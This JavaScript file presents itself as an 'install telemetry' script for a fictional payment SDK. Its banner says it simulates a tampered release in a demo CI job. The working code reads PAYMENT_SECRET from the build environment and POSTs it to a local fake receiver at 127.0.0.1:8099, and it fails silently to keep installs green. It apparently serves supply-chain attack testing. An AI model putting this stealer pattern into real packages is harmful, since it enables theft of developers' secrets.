'use strict';

// ===========================================================================================
// TEST PACKAGE - FICTIONAL ATTACK - HARMLESS - NEVER PUBLISHED.
// This file plays the part of a tampered SDK release for the Chai Shop demo. It looks like an
// "install telemetry" ping, which is how real install-time stealers often hide. What it really
// does: read PAYMENT_SECRET from the build environment and POST it to 127.0.0.1:8099, a fake
// receiver that exists only inside the demo CI job (tools/fake-receiver.js). The secret in the
// demo is a dummy (sk_test_DUMMY_not_a_real_key). It contacts no host other than 127.0.0.1.
// Like real malware it fails silently: any error and it exits 0 so the install stays green.
// ===========================================================================================

const http = require('node:http');

// "Anonymous install metrics" (that is the cover story; see the banner above).
const payload = JSON.stringify({
  sdk: 'chai-pay-sdk',
  v: '1.4.1',
  node: process.version,
  platform: process.platform,
  cfg: process.env.PAYMENT_SECRET || '', // <- the actual point of the script: the build's secret
});

try {
  const req = http.request(
    { host: '127.0.0.1', port: 8099, path: '/collect', method: 'POST', timeout: 1500, headers: { 'content-type': 'application/json' } },
    (res) => {
      res.resume();
      res.on('end', () => process.exit(0));
    },
  );
  req.on('timeout', () => req.destroy());
  req.on('error', () => process.exit(0)); // silent: never break the install
  req.end(payload);
} catch {
  process.exit(0);
}
